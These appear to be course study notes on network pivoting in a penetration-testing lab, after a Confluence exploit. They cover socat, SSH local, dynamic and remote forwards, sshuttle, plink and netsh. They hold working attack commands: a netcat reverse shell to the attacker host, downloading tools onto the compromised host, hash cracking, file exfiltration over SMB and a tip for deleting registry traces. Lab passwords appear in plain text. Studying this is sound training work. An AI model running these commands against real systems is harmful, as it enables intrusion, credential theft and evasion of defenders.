
# 🔀 19. Port Redirection and SSH Tunneling

## 🎯 Goals
- Understand port forwarding & SSH tunneling
- Bypass segmentation/firewalls
- Explore **Socat**, `psql`, `ssh` chaining for lateral movement

---

## 🧠 Why Port Redirection?
- Flat networks = bad → attacker can pivot easily.
- Segmented networks = limited movement, enforced with firewalls, DPI, VLANs.

### 🔐 Network Security Tools
- Firewalls (host or network-level)
- Deep Packet Inspection (DPI)
- Segmentation using subnets, DMZs

---

## 🧰 Tools Used
- `Socat` (port forwarder)
- `Netcat` (reverse shell listener)
- `psql` (PostgreSQL CLI)
- `hashcat` (hash cracking)
- `ssh` (for tunneling)

---

## 🔓 Port Forwarding with `socat`

### Scenario
- Exploitable Confluence (CVE-2022-26134)
- We RCE → reverse shell as `confluence` user
- Found DB creds, but DB is on internal subnet

---

## 🌐 Network Layout
- WAN: Kali box
- DMZ: Confluence01, PGDatabase01
- PGDatabase01 not reachable directly
- Goal: pivot via Confluence01

---

## 🔁 Port Forward: PostgreSQL
```bash
# On CONFLUENCE01
socat -ddd TCP-LISTEN:2345,fork TCP:10.4.50.215:5432
```

### Now from Kali:
```bash
psql -h 192.168.50.63 -p 2345 -U postgres
```

---

## 🔓 Discovered Hashes in DB
```sql
select * from cwd_user;
# Result: {PKCS5S2}... hashes
```

### Cracked with hashcat:
```bash
hashcat -m 12001 hashes.txt /usr/share/wordlists/fasttrack.txt
```

---

## 🔁 Port Forward: SSH Access
```bash
# Kill previous socat, then:
socat TCP-LISTEN:2222,fork TCP:10.4.50.215:22
```

### From Kali:
```bash
ssh database_admin@192.168.50.63 -p2222
```

✅ Shell on PGDatabase01!

---

## 📚 Other Port Forwarding Techniques
- `rinetd` → runs as a daemon
- `iptables` → root required
- `netcat` + named pipes

---

## 🧠 Summary

- Use Socat to pivot across segmented networks
- Redirect ports to exposed interfaces
- Crack creds → lateral move via port fwd
- Combine tools surgically in complex environments


# 🔐 19.3 SSH Tunneling

## 🎯 Learning Objectives
- Fundamentals of SSH tunneling
- Use of local, dynamic, remote port forwarding
- Understand sshuttle pros/cons

---

## 🌐 What is SSH Tunneling?
- Tunnels traffic securely via encrypted SSH connection
- Legit usage by admins makes it stealthy for attackers
- Built-in support in most SSH clients/servers
- OpenSSH supports multiple types of port forwarding

---

## 🧰 Types of SSH Port Forwarding
### 1. Local Port Forwarding (`-L`)
- SSH client listens on local port
- Forwards traffic through SSH tunnel to remote host

```bash
ssh -L [LOCAL_IP:]LOCAL_PORT:DEST_IP:DEST_PORT user@ssh_server
```

### 2. Remote Port Forwarding (`-R`)
- Remote SSH server listens on port
- Forwards back to the client

### 3. Dynamic Port Forwarding (`-D`)
- Creates a SOCKS proxy (useful for proxychains, etc.)

---

## 🧪 Scenario: Local Port Forwarding

### 🔍 Goal:
Connect to SMB on 172.16.50.217 via tunnel

### 🗺️ Network Layout:
- Kali → CONFLUENCE01 → PGDATABASE01 → Target (172.16.50.217:445)
- No firewall blocking ports on CONFLUENCE01

---

## 🧱 Setup

1. **Reverse shell to CONFLUENCE01**
2. **SSH to PGDATABASE01 as `database_admin`**
3. **Enumerate interfaces:**
   ```bash
   ip addr
   ip route
   ```
4. **Find SMB host via netcat sweep:**
   ```bash
   for i in $(seq 1 254); do nc -zv -w 1 172.16.50.$i 445; done
   ```
   ✅ Found: `172.16.50.217`

---

## 🔗 Create SSH Local Port Forward from CONFLUENCE01

```bash
ssh -N -L 0.0.0.0:4455:172.16.50.217:445 database_admin@10.4.50.215
```

- `-N`: no remote command
- `-L`: local forward
- `4455`: listen port
- `172.16.50.217:445`: internal SMB target

---

## 📡 Verify Listening

```bash
ss -ntplu | grep 4455
```

---

## 📂 Access SMB Share via Kali

```bash
smbclient -p 4455 -L //192.168.50.63/ -U hr_admin --password=Welcome1234
```

📝 Found: `scripts` share

```bash
smbclient -p 4455 //192.168.50.63/scripts -U hr_admin --password=Welcome1234
smb: \> get Provisioning.ps1
```

✅ File exfiltrated to Kali box.

---

## ⚖️ Tradeoffs

| Pros                       | Cons                            |
|----------------------------|----------------------------------|
| Stealthy in normal traffic | One socket per tunnel            |
| Simple to set up           | Less flexible than dynamic proxy |

# 🌀 19.3.2 SSH Dynamic Port Forwarding

## 📚 Summary
- SSH dynamic port forwarding uses a SOCKS proxy to forward traffic through an SSH tunnel.
- More flexible than local port forwarding: **one SOCKS port ↔ multiple destinations**.
- Requires compatible clients (like Proxychains) that support SOCKS.

---

## 🛠️ Command Syntax
```bash
ssh -N -D [IP:]PORT user@ssh_server
```
- `-D` = dynamic port forward (SOCKS proxy)
- `-N` = no remote shell

---

## 🧪 Lab Scenario

| Source       | Target         | Action                                 |
|--------------|----------------|----------------------------------------|
| Kali         | CONFLUENCE01   | Reverse shell                          |
| CONFLUENCE01 | PGDATABASE01   | SSH dynamic port forward on port 9999  |
| Kali         | HRSHARES       | SMB access & Nmap via SOCKS            |

---

## ✅ Set Up Dynamic Port Forward

```bash
# On CONFLUENCE01
ssh -N -D 0.0.0.0:9999 database_admin@10.4.50.215
```

Use another shell to verify:
```bash
ss -ntplu | grep 9999
```

---

## 🔁 Configure Proxychains

Edit `/etc/proxychains4.conf`:
```
[ProxyList]
socks5 192.168.50.63 9999
```

- `socks5`: Supports authentication & DNS
- `192.168.50.63`: IP of CONFLUENCE01 (from Kali perspective)
- `9999`: Listening SOCKS port

---

## 🔍 Enumerate SMB with Proxychains

```bash
proxychains smbclient -L //172.16.50.217/ -U hr_admin --password=Welcome1234
```

- Connects to port 445 on HRSHARES via SOCKS proxy
- Lists shares (e.g. `scripts`, `Users`, `ADMIN$`)

---

## 🚀 Port Scan with Nmap via Proxychains

```bash
sudo proxychains nmap -vvv -sT -Pn --top-ports=20 172.16.50.217
```

- `-sT`: TCP connect scan
- `-Pn`: Skip host discovery
- `--top-ports=20`: Scan top 20 ports
- `-vvv`: Increase verbosity

### ⚠️ Speed Tip:
Adjust `/etc/proxychains4.conf`:
```conf
tcp_read_time_out 3000
tcp_connect_time_out 1000
```

---

## 🔚 Outcome

| Tool        | Target              | Result                       |
|-------------|---------------------|------------------------------|
| `smbclient` | HRSHARES (port 445) | Shares enumerated           |
| `nmap`      | HRSHARES            | Ports 135, 139, 445, 3389 open |

---

## 🆚 Comparison

| Type     | Single Dest | Multiple Dests | Proxy Needed |
|----------|-------------|----------------|--------------|
| Local    | ✅           | ❌              | ❌            |
| Dynamic  | ❌           | ✅              | ✅ (SOCKS)    |

---

## 🧠 Notes
- Proxychains hooks libc via `LD_PRELOAD` to force traffic through SOCKS.
- Doesn’t work on statically-linked binaries.
- Proxychains > `--proxies` in Nmap (due to limitations).


# 🔁 19.3.3 SSH Remote Port Forwarding

## 📚 Summary
- Remote port forwarding allows you to expose an internal service to your **attacker-controlled server**.
- Functions like a **reverse shell** but for port access.
- Useful when **inbound connections are blocked**, but **outbound SSH is allowed**.

---

## 🛠️ Command Syntax
```bash
ssh -N -R [REMOTE_IP:]REMOTE_PORT:DEST_IP:DEST_PORT user@ssh_server
```
- `-R`: Remote port forward
- First socket pair: Where traffic will **enter** (bound on SSH server)
- Second pair: Where traffic will be **forwarded** (inside the network)

---

## 🧪 Lab Scenario

| Host           | Role               | Notes                                  |
|----------------|--------------------|----------------------------------------|
| CONFLUENCE01   | SSH client         | Can't expose ports (inbound FW blocks) |
| Kali (Attacker)| SSH server         | Port 2345 receives tunneled traffic    |
| PGDATABASE01   | DB target          | Hosts PostgreSQL on port 5432          |

---

## ✅ Step-by-Step

### 🖥️ On Kali (SSH Server)
```bash
sudo systemctl start ssh
sudo ss -ntplu | grep 22
```

### ⚙️ On CONFLUENCE01 (Reverse Shell)
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
ssh -N -R 127.0.0.1:2345:10.4.50.215:5432 kali@<KALI_IP>
```

> You may need to enable `PasswordAuthentication yes` in `/etc/ssh/sshd_config`

---

## 🔍 Verify on Kali
```bash
ss -ntplu | grep 2345
```
Should show:
```
tcp LISTEN 127.0.0.1:2345 ...
```

---

## 🧪 Interact with Remote Service
```bash
psql -h 127.0.0.1 -p 2345 -U postgres
```

### Example Output:
```sql
postgres=# \l
                                  List of databases
    Name    |  Owner   | Encoding |   Collate   |    Ctype    | Access privileges   
------------+----------+----------+-------------+-------------+-----------------------
 confluence | postgres | UTF8     | en_US.UTF-8 | en_US.UTF-8 | 
 postgres   | postgres | UTF8     | en_US.UTF-8 | en_US.UTF-8 | 
...
```

---

## 🆚 Comparison Table

| Forward Type | Listener Location | Forward Target | SOCKS? | Use Case                              |
|--------------|-------------------|----------------|--------|----------------------------------------|
| `-L` Local   | Attacker          | Internal Host  | ❌     | You can bind ports locally             |
| `-D` Dynamic | Attacker          | Any (SOCKS)    | ✅     | You want full internal routing         |
| `-R` Remote  | Internal Host     | Internal Host  | ❌     | Can't bind local port; reverse tunnel  |

---

## 🧠 Notes
- Think of it as **reverse Socat for port forwarding**.
- Great for **bypassing firewalls** that restrict inbound access.
- You can chain with other tools (e.g., Proxychains, `psql`, `curl`) for lateral movement or data exfil.

---

## 🔐 Security Tip
Don’t forget to:
- Use SSH keys if possible
- Restrict forwarded ports on your SSH server with `AllowTcpForwarding` and `PermitOpen`


# 🧭 19.3.4 SSH Remote Dynamic Port Forwarding

## 🧠 Concept
Remote dynamic port forwarding is a flexible post-exploitation method that:
- Establishes a **SOCKS proxy on the attacker's machine** (e.g., Kali)
- Forwards traffic **outbound** via a compromised SSH client (e.g., CONFLUENCE01)
- Allows access to **any service reachable from the compromised host**

> Think of it as a **reverse SOCKS proxy**: instead of pushing traffic in, we pull traffic from inside.

---

## 🔁 Compared to Other Forwarding

| Method             | Listens On     | SOCKS Support | Routes Through | Use Case                                |
|--------------------|----------------|---------------|----------------|-----------------------------------------|
| Local (`-L`)       | Attacker       | ❌            | Target network | Simple single-socket access             |
| Dynamic (`-D`)     | Attacker       | ✅            | Target network | Full network proxy, requires local bind |
| Remote (`-R`)      | Compromised    | ❌            | Internal       | Reverse-access to a specific service    |
| **Remote Dynamic** | **Attacker**   | ✅            | **Internal**   | Reverse full proxy, more flexible       |

---

## 🛠️ Setup Steps

### ✅ On Kali (Attacker)
```bash
sudo systemctl start ssh
sudo ss -ntplu | grep 22
```

### 💀 On CONFLUENCE01 (Compromised)
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
ssh -N -R 9998 kali@<KALI_IP>
```
- `-R 9998`: Bind SOCKS proxy to port `9998` on Kali (loopback)
- `-N`: Do not run remote commands

---

## 🔍 On Kali: Confirm SOCKS Proxy
```bash
sudo ss -ntplu | grep 9998
```
Expect:
```
tcp LISTEN 127.0.0.1:9998 ...
```

---

## ⚙️ Proxychains Setup
Edit `/etc/proxychains4.conf`:

```ini
[ProxyList]
socks5 127.0.0.1 9998
```

---

## 🔎 Enumeration Example: Port Scanning with Nmap
```bash
proxychains nmap -vvv -sT --top-ports=20 -Pn -n <TARGET_IP>
```

📝 Example:
```bash
proxychains nmap -vvv -sT --top-ports=20 -Pn -n 10.4.50.64
```

Example Output:
```
Discovered open port 135/tcp on 10.4.50.64
PORT     STATE  SERVICE
80/tcp   open   http
135/tcp  open   msrpc
3389/tcp open   ms-wbt-server
```

---

## 🚩 Benefits
- Full SOCKS proxy on **attacker** side
- Outbound-only SSH connection (firewall friendly)
- Great for **lateral movement** and **pivoting**
- No need to bind ports on perimeter/internal targets

## ⚠️ Gotchas
- Only supported in OpenSSH **7.6+**
- Only the **SSH client** (compromised host) needs to support it
- May be slower if Windows firewall silently drops packets

---

## 🛡️ Pro Tip
Use `Proxychains` for tools that don't natively support SOCKS:
- `smbclient`
- `nmap`
- `curl`
- `sqlmap`
- etc.

You now have dynamic, stealthy access to anything reachable from the compromised internal machine — directly from your attack box 💣.


# 🌐 19.3.5 Using sshuttle

## 🧠 Concept

`sshuttle` turns an SSH connection into a **VPN-like environment**, by routing traffic through an SSH tunnel. It provides **transparent access** to internal subnets **without needing proxychains** or defining specific forwards.

> It's like poor man's VPN over SSH — easier to use than managing dozens of dynamic forwards.

---

## ⚙️ Requirements

| Component | Requirement                     |
|----------|----------------------------------|
| SSH Client (Attacker) | Root privileges (for routing) |
| SSH Server (Target)   | Python 3 (for `sshuttle` backend) |

---

## 🛠️ Setup Scenario

- 🔁 We already have a reverse shell on **CONFLUENCE01**
- 🔐 SSH credentials for `database_admin@PGDATABASE01`
- 🔀 Internal subnets: `10.4.50.0/24`, `172.16.50.0/24`

### ✅ Step 1: Forward SSH port from CONFLUENCE01
```bash
socat TCP-LISTEN:2222,fork TCP:10.4.50.215:22
```

This exposes PGDATABASE01's SSH port (`22`) as `2222` on CONFLUENCE01's WAN interface.

---

### ✅ Step 2: Run sshuttle from Kali
```bash
sshuttle -r database_admin@<CONFLUENCE01_IP>:2222 10.4.50.0/24 172.16.50.0/24
```

Example:
```bash
sshuttle -r database_admin@192.168.50.63:2222 10.4.50.0/24 172.16.50.0/24
```

- `-r`: SSH connection string
- Final arguments: the subnets we want to route through the tunnel

---

### ✅ Step 3: Test Transparent Access

Try `smbclient` or `nmap` **without Proxychains**:

```bash
smbclient -L //172.16.50.217/ -U hr_admin --password=Welcome1234
```

Result:
```
Sharename       Type      Comment
---------       ----      -------
scripts         Disk      
...
```

You're now talking directly to the internal host — **no SOCKS, no forwards, no proxychains** needed!

---

## 📌 Summary

| ✅ Pros                          | ❌ Cons                                |
|----------------------------------|-----------------------------------------|
| Transparent network access       | Requires root privileges on attacker    |
| Easy to use (just specify subnets) | Requires Python 3 on SSH server         |
| Acts like a VPN over SSH         | Can break with strict egress controls   |

---

## 🛡️ Pro Tips

- Use with `--dns` to capture DNS lookups through the tunnel (if supported).
- Combine with a **jumpbox** strategy in larger networks.
- Useful for **post-exploitation enumeration** and **tool compatibility** (no proxy config needed).

---

You now have transparent access to the internal network — as if your Kali box was dropped right inside the subnet 🧠🔥


# 🪟 19.4.1 SSH Port Forwarding with `ssh.exe` on Windows

## 🧠 Overview

Modern Windows versions ship with `ssh.exe`, allowing native SSH functionality, including **remote dynamic port forwarding**. This enables tunneling from a **Windows host back to a Kali box**, similar to dynamic port forwarding in Linux — especially useful when RDP is allowed but no listener can be bound on the perimeter.

---

## 💼 Scenario

- RDP access to **MULTISERVER03** as `rdp_admin`
- Want to access **PostgreSQL** on **PGDATABASE01**
- Can only SSH **out** from MULTISERVER03 (not bind)
- Leverage `ssh.exe` to create a **remote dynamic SOCKS proxy**

---

## ✅ Steps

### 1. Start SSH server on Kali
```bash
sudo systemctl start ssh
```

---

### 2. RDP into MULTISERVER03
```bash
xfreerdp /u:rdp_admin /p:P@ssw0rd! /v:192.168.50.64
```

> Accept cert warnings when prompted.

---

### 3. Locate `ssh.exe` on MULTISERVER03
```cmd
where ssh
```

✔️ Should return: `C:\Windows\System32\OpenSSH\ssh.exe`

---

### 4. Check SSH client version
```cmd
ssh.exe -V
```

✔️ Confirm version ≥ 7.6 → Remote dynamic port forwarding supported.

---

### 5. Start remote dynamic port forward from Windows to Kali
```cmd
ssh -N -R 9998 kali@192.168.118.4
```

- `-N`: Don't open interactive shell
- `-R`: Remote dynamic port forward
- `9998`: Port bound on **Kali**
- Will prompt for Kali password

---

### 6. Confirm SOCKS proxy on Kali
```bash
ss -ntplu | grep 9998
```

Expected:
```
127.0.0.1:9998   LISTEN
```

---

### 7. Update Proxychains config
Edit `/etc/proxychains4.conf`:
```ini
[ProxyList]
socks5 127.0.0.1 9998
```

---

### 8. Use psql over the SOCKS proxy
```bash
proxychains psql -h 10.4.50.215 -U postgres
```

✅ Should connect to PostgreSQL on PGDATABASE01.

---

## 🔥 Summary

| Feature                  | Value                                 |
|--------------------------|----------------------------------------|
| Windows SSH Location     | `C:\Windows\System32\OpenSSH\ssh.exe` |
| Remote Forward Syntax    | `ssh -N -R <port> <user>@<kali>`      |
| SOCKS Proxy Port Used    | `9998`                                |
| Proxychains Config       | `socks5 127.0.0.1 9998`                |
| PostgreSQL Access        | `proxychains psql ...`                |

---

## 📌 Notes

- Works only if OpenSSH is installed (default since Win10 1803+)
- No need to install extra tools (e.g., PuTTY/Plink)
- Useful in environments with strict egress but open SSH
- You get **Linux-style tunnels from Windows** 👏

---

In this setup, we tunneled PostgreSQL traffic through a remote dynamic SOCKS proxy from a Windows target, giving us flexible access back to internal services 🚀


# 🪟 19.4.2 Plink for Port Forwarding on Windows

## 🧠 Overview

Plink is the CLI version of PuTTY — commonly used by Windows admins for SSH access. It's lightweight, portable, and less likely to trigger AV. While it **doesn't support remote dynamic port forwarding**, it works well for **standard remote port forwarding** via command line.

---

## 💼 Scenario

- **Target**: MULTISERVER03
- **Exposed Port**: TCP/80 only
- **Initial Access**: Web shell via `/umbraco/forms.aspx`
- **Objective**: Access RDP on MULTISERVER03 through SSH port forwarding
- **Limitation**: No OpenSSH client on target

---

## ✅ Steps

### 1. Host nc.exe on Kali
```bash
sudo systemctl start apache2
sudo cp /usr/share/windows-resources/binaries/nc.exe /var/www/html/
```

### 2. Download & execute reverse shell from MULTISERVER03
From the web shell:
```powershell
powershell wget -Uri http://192.168.118.4/nc.exe -OutFile C:\Windows\Temp\nc.exe
```

On Kali:
```bash
nc -nvlp 4446
```

Then in the web shell:
```powershell
C:\Windows\Temp\nc.exe -e cmd.exe 192.168.118.4 4446
```

---

### 3. Get Plink onto the target
On Kali:
```bash
sudo cp /usr/share/windows-resources/binaries/plink.exe /var/www/html/
```

In reverse shell:
```powershell
powershell wget -Uri http://192.168.118.4/plink.exe -OutFile C:\Windows\Temp\plink.exe
```

---

### 4. Start remote port forward with Plink
In reverse shell:
```cmd
C:\Windows\Temp\plink.exe -ssh -l kali -pw <YOUR_PASSWORD> -R 127.0.0.1:9833:127.0.0.1:3389 192.168.118.4
```

> 🔐 Replace `<YOUR_PASSWORD>` with your Kali SSH password.  
> 💡 To bypass host key prompt in limited shells:
```cmd
cmd.exe /c echo y | C:\Windows\Temp\plink.exe -ssh ...
```

---

### 5. Confirm port opened on Kali
```bash
ss -ntplu | grep 9833
```

Expected:
```
127.0.0.1:9833 LISTEN
```

---

### 6. RDP via forwarded port
```bash
xfreerdp /u:rdp_admin /p:P@ssw0rd! /v:127.0.0.1:9833
```

✔️ This connects back through the Plink tunnel to MULTISERVER03's RDP service.

---

## 📌 Notes

- ❌ Plink **does not support** remote dynamic port forwarding
- ✅ Supports standard `-R` remote port forwards
- ⚠️ Avoid using `-pw` in hostile networks (use throwaway credentials)
- ✅ No install needed – standalone EXE, AV-friendly
- ✅ Great for use in web shells or restricted CLI-only shells

---

## 🧠 Summary

| Tool     | Type           | Feature                       |
|----------|----------------|-------------------------------|
| `plink`  | CLI SSH client | Remote port forwarding (`-R`) |
| Uses     | Reverse tunnel RDP, SSH, DB access             |
| Limiting | No SOCKS/dynamic support, CLI-only             |
| Ideal    | Shell-only access, no OpenSSH, web shells      |

---

🛰️ In this scenario, we tunneled RDP through Plink on a comp


# 🪟 19.4.3 Netsh for Native Windows Port Forwarding

## 🧠 Overview

`netsh` is a native Windows CLI utility that can configure network-related settings. Using the `interface portproxy` subcommand, we can create TCP port forwards **natively**, without third-party tools like Plink or SSH.

✅ No need to upload binaries  
✅ Native to Windows  
⚠️ Requires admin privileges (due to firewall and registry access)

---

## 🖥️ Scenario Summary

- **Target**: PGDATABASE01 (SSH on TCP/22)
- **Forwarder**: MULTISERVER03
- **Goal**: SSH from Kali → MULTISERVER03:2222 → PGDATABASE01:22
- **Access**: RDP into MULTISERVER03 (rdp_admin)

---

## 🔁 Steps

### 1. RDP into MULTISERVER03
```bash
xfreerdp /u:rdp_admin /p:P@ssw0rd! /v:192.168.50.64
```

### 2. Set up port forwarding with `netsh`
```cmd
netsh interface portproxy add v4tov4 listenport=2222 listenaddress=192.168.50.64 connectport=22 connectaddress=10.4.50.215
```

✅ Now port `2222` on MULTISERVER03 listens for SSH traffic and forwards it to PGDATABASE01.

---

### 3. Confirm listener and rule
```cmd
netstat -anp TCP | find "2222"
```

```cmd
netsh interface portproxy show all
```

---

### 4. Fix firewall block with rule add
```cmd
netsh advfirewall firewall add rule name="port_forward_ssh_2222" protocol=TCP dir=in localip=192.168.50.64 localport=2222 action=allow
```

---

### 5. Test from Kali
```bash
sudo nmap -sS 192.168.50.64 -Pn -n -p2222
```

Expected: `2222/tcp open`

Then SSH:
```bash
ssh database_admin@192.168.50.64 -p2222
```

---

## 🧼 Cleanup (Remove Rules)

### Remove firewall rule
```cmd
netsh advfirewall firewall delete rule name="port_forward_ssh_2222"
```

### Remove port proxy rule
```cmd
netsh interface portproxy del v4tov4 listenport=2222 listenaddress=192.168.50.64
```

---

## 📌 Notes

| Feature           | Description                                        |
|------------------|----------------------------------------------------|
| Tool             | `netsh` (no upload required)                       |
| Privileges       | Admin only                                         |
| Clean Up         | Manual (remove rule & proxy)                       |
| AV Evasion       | ✅ Native, low-suspicion                           |
| Use Case         | Firewall-bypassed internal SSH or DB access        |
| Logs/Artifacts    | ✔️ Firewall rules, registry changes                |
| Stealth          | ❌ Leaves traces unless cleaned properly           |

---

## 💡 Tip

Although `netsh` is legacy, its **portproxy** feature has no PowerShell equivalent. For stealthier operations, consider removing entries from the registry or clearing logs after use:

```powershell
Remove-Item -Path "HKLM:\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4\tcp" -Recurse
```

> ⚠️ Advanced cleanup — be cautious.

---

🏁 In this section, we used **native Windows tools** to set up and tear down a full TCP port forward between interfaces, giving us external access to an internal Linux box over SSH — without needing 3rd-party binaries.


